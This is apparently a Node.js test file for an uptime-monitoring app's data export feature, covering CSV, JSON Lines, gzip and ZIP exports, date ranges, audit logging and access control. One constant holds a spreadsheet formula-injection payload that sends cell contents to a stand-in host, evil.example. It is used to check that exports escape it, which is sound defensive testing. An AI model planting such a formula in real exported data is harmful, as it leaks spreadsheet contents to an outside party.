'use strict';
// Data export (CSV, JSON Lines, ZIP, date ranges) and the CSV reports, including spreadsheet-formula protection.
const { test, before, after } = require('node:test');
const assert = require('node:assert/strict');
const zlib = require('node:zlib');
const h = require('./helpers');

const EVIL = '=HYPERLINK("http://evil.example/?x="&A1,"click")';
const COLS = {
  checks: ['time_iso', 'time_ms', 'monitor_id', 'monitor_name', 'type', 'target', 'result', 'response_ms', 'error'],
  events: ['time_iso', 'time_ms', 'event', 'monitor_id', 'monitor_name', 'details'],
  incidents: ['incident_id', 'monitor_id', 'monitor_name', 'started_iso', 'ended_iso', 'duration_ms', 'status', 'reason'],
  monitors: ['monitor_id', 'name', 'type', 'target', 'port', 'interval_seconds', 'alert_emails', 'paused', 'dns_record', 'dns_server', 'warning_days', 'strict_certificate_check', 'deleted']
};
let srv, admin, live, viewer, okId, evilId;
const exp = (q = '') => admin.get('/api/data/export?' + q);
const table = r => { const rows = h.parseCsv(r.text), head = rows.shift(); return rows.filter(x => x.length > 1 || x[0] !== '').map(x => Object.fromEntries(head.map((k, i) => [k, x[i]]))); };

before(async () => {
  ({ srv, admin } = await h.startWithAdmin()); live = await h.tcpListener();
  const closed = await h.tcpListener(); const dead = closed.port; await closed.close();
  okId = (await admin.post('/api/monitors', { name: 'Healthy service', type: 'tcp', target: '127.0.0.1', port: live.port })).data.id;
  evilId = (await admin.post('/api/monitors', { name: EVIL, type: 'tcp', target: '127.0.0.1', port: dead, confirm: 1, email: 'ops@example.test' })).data.id;
  await h.waitFor(async () => { const c = (await admin.get('/api/data/count?range=all')).data; return c.checks >= 2 && c.incidents >= 1; }, { timeout: 20000, label: 'check results and an incident' });
  viewer = await h.addUser(srv, admin, 'viewer');
});
after(async () => { await live.close(); await srv.stop(); h.rmDir(srv.dir); });

test('counts per data set, and a bad date range is refused', async () => {
  const c = (await admin.get('/api/data/count?range=all')).data;
  assert.ok(c.checks >= 2 && c.events >= 2 && c.incidents === 1 && c.monitors === 2, JSON.stringify(c));
  for (const q of ['range=custom&from=2026-02-01&to=2026-01-01', 'range=custom', 'range=custom&from=nonsense&to=2026-01-01']) assert.equal((await admin.get('/api/data/count?' + q)).status, 400, q);
  assert.equal((await admin.get('/api/data/export?set=checks&range=custom&from=2026-02-01&to=2026-01-01')).status, 400);
  assert.equal((await admin.get('/api/data/count?range=7')).data.checks, c.checks);
  assert.equal((await admin.get('/api/data/count?range=custom&from=2000-01-01&to=2000-01-31')).data.checks, 0);
});

test('check results export as CSV with the documented columns, a BOM, and a sensible file name', async () => {
  const r = await exp('set=checks&format=csv&range=all'); assert.equal(r.status, 200);
  assert.match(r.headers.get('content-type'), /text\/csv/); assert.match(r.headers.get('content-disposition'), /^attachment; filename=nexuswatch-checks-all-time-\d{4}-\d\d-\d\d\.csv$/);
  assert.equal(r.buf[0], 0xef); assert.equal(r.buf[1], 0xbb); assert.equal(r.buf[2], 0xbf, 'UTF-8 byte-order mark so Excel reads it correctly');
  assert.deepEqual(h.parseCsv(r.text)[0], COLS.checks);
  const rows = table(r); assert.ok(rows.length >= 2);
  const good = rows.find(x => x.monitor_id === okId); assert.equal(good.result, 'success'); assert.equal(good.type, 'tcp'); assert.equal(good.target, '127.0.0.1');
  assert.match(good.time_iso, /^\d{4}-\d\d-\d\dT\d\d:\d\d:\d\d\.\d{3}Z$/); assert.equal(new Date(good.time_iso).getTime(), Number(good.time_ms)); assert.match(good.response_ms, /^\d+$/);
  const bad = rows.find(x => x.monitor_id === evilId); assert.equal(bad.result, 'failed'); assert.equal(bad.response_ms, ''); assert.equal(bad.error, 'ECONNREFUSED');
});

test('spreadsheet formulas in monitor names are defused in every export', async () => {
  const safe = "'" + EVIL;
  const checks = table(await exp('set=checks&range=all')), inc = table(await exp('set=incidents&range=all')), mon = table(await exp('set=monitors&range=all'));
  assert.ok(checks.some(x => x.monitor_name === safe)); assert.ok(inc.some(x => x.monitor_name === safe)); assert.ok(mon.some(x => x.name === safe));
  for (const rows of [checks, inc, mon]) for (const row of rows) for (const v of Object.values(row)) assert.ok(!/^[=+\-@]/.test(v) || /^-?\d/.test(v) && !/^[=+@]/.test(v), 'a cell starts like a formula: ' + v);
  const rep = await admin.get('/api/reports.csv?period=weekly'); assert.equal(rep.status, 200); assert.match(rep.headers.get('content-type'), /text\/csv/);
  assert.ok(rep.text.includes(`"'=HYPERLINK(`)); assert.ok(!rep.text.includes(',"=HYPERLINK(') && !rep.text.includes('\n"=HYPERLINK('));
  assert.match(rep.headers.get('content-disposition'), /nexuswatch-weekly-report\.csv/);
});

test('events, incidents and monitors exports contain the right rows', async () => {
  const ev = table(await exp('set=events&range=all')); assert.deepEqual(h.parseCsv((await exp('set=events')).text)[0], COLS.events);
  assert.ok(ev.some(x => x.event === 'monitor_add')); assert.ok(ev.some(x => x.event === 'incident_open' && x.monitor_id === evilId)); assert.ok(ev.some(x => x.event === 'login'));
  const inc = table(await exp('set=incidents&range=all')); assert.deepEqual(h.parseCsv((await exp('set=incidents')).text)[0], COLS.incidents);
  assert.equal(inc.length, 1); assert.equal(inc[0].status, 'ongoing'); assert.equal(inc[0].ended_iso, ''); assert.equal(inc[0].reason, 'ECONNREFUSED'); assert.ok(Number(inc[0].duration_ms) >= 0);
  const mon = table(await exp('set=monitors')); assert.deepEqual(h.parseCsv((await exp('set=monitors')).text)[0], COLS.monitors);
  assert.deepEqual(mon.map(x => x.monitor_id).sort(), [okId, evilId].sort()); const m = mon.find(x => x.monitor_id === okId);
  assert.deepEqual([m.type, m.port, m.interval_seconds, m.paused, m.deleted], ['tcp', String(live.port), '300', 'no', 'no']);
});

test('JSON Lines and compressed downloads', async () => {
  const r = await exp('set=checks&format=jsonl&range=all'); assert.equal(r.status, 200); assert.match(r.headers.get('content-type'), /ndjson/); assert.match(r.headers.get('content-disposition'), /\.jsonl$/);
  const lines = r.text.trim().split('\n').map(l => JSON.parse(l)); assert.ok(lines.length >= 2);
  for (const l of lines) assert.deepEqual(Object.keys(l), COLS.checks);
  assert.ok(lines.some(l => l.monitor_id === okId && l.result === 'success'));
  const gz = await exp('set=checks&format=csv&range=all&gz=1'); assert.match(gz.headers.get('content-disposition'), /\.csv\.gz$/);
  assert.deepEqual(h.parseCsv(zlib.gunzipSync(gz.buf).toString('utf8'))[0], COLS.checks);
});

test('date ranges: last N days includes today, a past window is empty but keeps the header', async () => {
  assert.ok(table(await exp('set=checks&range=7')).length >= 2); assert.ok(table(await exp('set=checks&range=custom&from=2000-01-01&to=2000-12-31')).length === 0);
  const empty = await exp('set=checks&range=custom&from=2000-01-01&to=2000-12-31'); assert.deepEqual(h.parseCsv(empty.text)[0], COLS.checks); assert.match(empty.headers.get('content-disposition'), /2000-01-01_to_2000-12-31/);
  const today = new Date().toISOString().slice(0, 10); assert.ok(table(await exp(`set=checks&range=custom&from=${today}&to=${today}`)).length >= 2, 'the end date includes the whole day');
});

test('"everything" is a ZIP with a README and one file per data set', async () => {
  const r = await exp('set=all&range=all'); assert.equal(r.status, 200); assert.match(r.headers.get('content-type'), /zip/); assert.equal(r.buf.subarray(0, 2).toString(), 'PK');
  assert.deepEqual(h.zipNames(r.buf).sort(), ['README.txt', 'checks.csv', 'events.csv', 'incidents.csv', 'monitors.csv']);
  const j = await exp('set=all&format=jsonl&range=7'); assert.deepEqual(h.zipNames(j.buf).sort(), ['README.txt', 'checks.jsonl', 'events.jsonl', 'incidents.jsonl', 'monitors.jsonl']);
  assert.equal((await exp('set=bogus&range=all')).headers.get('content-disposition').includes('nexuswatch-all-'), true, 'an unknown set falls back to everything');
});

test('every export is written to the activity log, and viewers cannot export', async () => {
  const ev = (await admin.get('/api/events?limit=1000')).data.filter(e => e.type === 'data_export');
  assert.ok(ev.some(e => e.set === 'checks' && e.format === 'csv' && e.by === 'admin@example.test')); assert.ok(ev.some(e => e.set === 'all' && e.format === 'jsonl')); assert.ok(ev.some(e => e.set === 'checks' && e.range === 'last-7-days'));
  for (const p of ['/api/data/export?set=checks', '/api/data/count', '/api/data/info']) assert.equal((await viewer.get(p)).status, 403, p);
  assert.equal((await srv.client().get('/api/data/export?set=checks')).status, 401);
});
